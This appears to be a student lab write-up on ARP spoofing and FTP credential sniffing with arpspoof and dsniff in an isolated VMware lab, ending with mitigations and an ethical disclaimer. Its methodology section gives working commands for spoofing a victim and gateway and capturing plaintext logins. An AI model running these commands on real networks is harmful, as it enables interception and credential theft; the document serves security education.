# Network Sniffing & ARP Spoofing using dsniff

## Project Overview

This project demonstrates how a Man-in-the-Middle (MITM) attack can be performed in a controlled laboratory environment using the **dsniff** toolkit on Kali Linux.

The primary objective was to understand how insecure protocols such as **FTP** expose sensitive information when transmitted without encryption. By performing ARP spoofing between a victim machine and the gateway, network traffic was intercepted and FTP login credentials were captured for security analysis.

> **Note:** This project was conducted in an isolated lab environment for educational purposes only.

---

## Lab Setup

| Device | Operating System |
|---------|------------------|
| Attacker | Kali Linux |
| Victim | Windows |
| Network | VMware NAT Network |

### Tools Used

- dsniff
- arpspoof
- Kali Linux
- VMware Workstation

---

## Project Objective

The purpose of this lab was to:

- Learn how ARP Spoofing works.
- Understand the concept of a Man-in-the-Middle attack.
- Capture unencrypted FTP credentials using dsniff.
- Observe the risks of using insecure network protocols.
- Explore basic mitigation techniques against ARP spoofing attacks.

---

## Methodology

### 1. Enable IP Forwarding

IP forwarding was enabled on the attacker machine to allow traffic to pass through after ARP spoofing.

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

---

### 2. Perform ARP Spoofing

The attacker impersonated both the gateway and the victim using `arpspoof`.

Victim → Gateway

```bash
sudo arpspoof -i eth0 -t <Victim_IP> <Gateway_IP>
```

Gateway → Victim

```bash
sudo arpspoof -i eth0 -t <Gateway_IP> <Victim_IP>
```

This redirected the victim's traffic through the attacker machine.

---

### 3. Capture Credentials

After successful ARP spoofing, `dsniff` was executed to monitor network traffic.

```bash
sudo dsniff -i eth0
```

The tool captured FTP login credentials transmitted over the network in plaintext.

---

## Results

The experiment demonstrated that FTP credentials can be intercepted when transmitted over an unencrypted connection.

Example output:

```
Login: ftpuser
Password: password123
```

*(Sample credentials used for demonstration in the lab environment.)*

This highlights why plaintext protocols should not be used on modern networks.

---

## Screenshots

### ARP Spoofing

<img width="2361" height="768" alt="Arp Spoofing" src="https://github.com/user-attachments/assets/75a19284-cebf-4500-bca5-8afb37a2695f" />

<img width="2497" height="930" alt="ARP_SPOOFING" src="https://github.com/user-attachments/assets/45c37693-e321-4850-8f92-53bcc693da9e" />

### Password Sniffing

<img width="3324" height="1226" alt="Password Sniffing" src="https://github.com/user-attachments/assets/a07a9464-b6dc-4ba5-8818-ad01bc7cc559" />


---

## Why dsniff?

During this project, I selected **dsniff** because it provides a lightweight command-line approach for demonstrating credential sniffing on insecure protocols.

Compared to modern packet analyzers, dsniff focuses specifically on capturing authentication data, making it useful for learning how legacy network attacks work.

---

## Limitations

During testing, several limitations of dsniff were observed:

- Does not capture credentials from encrypted protocols such as HTTPS or SSH.
- Requires ARP spoofing on switched networks.
- Command-line only (no graphical interface).
- Mainly useful for legacy protocols like FTP.

---

## Security Recommendations

The lab demonstrates why organizations should:

- Replace FTP with SFTP or FTPS.
- Use HTTPS instead of HTTP.
- Deploy Dynamic ARP Inspection (DAI).
- Monitor suspicious ARP traffic.
- Encrypt sensitive network communications.

---

## Skills Demonstrated

- Network Security Fundamentals
- ARP Spoofing
- Man-in-the-Middle (MITM)
- Traffic Monitoring
- Credential Sniffing
- Kali Linux
- VMware Lab Environment
- Security Analysis

---

## Learning Outcome

Through this project, I gained hands-on experience in setting up a basic penetration testing lab and understanding how ARP spoofing can be used to intercept unencrypted network traffic. The exercise also reinforced the importance of secure communication protocols and defensive network configurations.

---

## Ethical Disclaimer

This project was performed only in a controlled laboratory environment for educational purposes. The techniques demonstrated should only be used on systems where explicit authorization has been obtained.
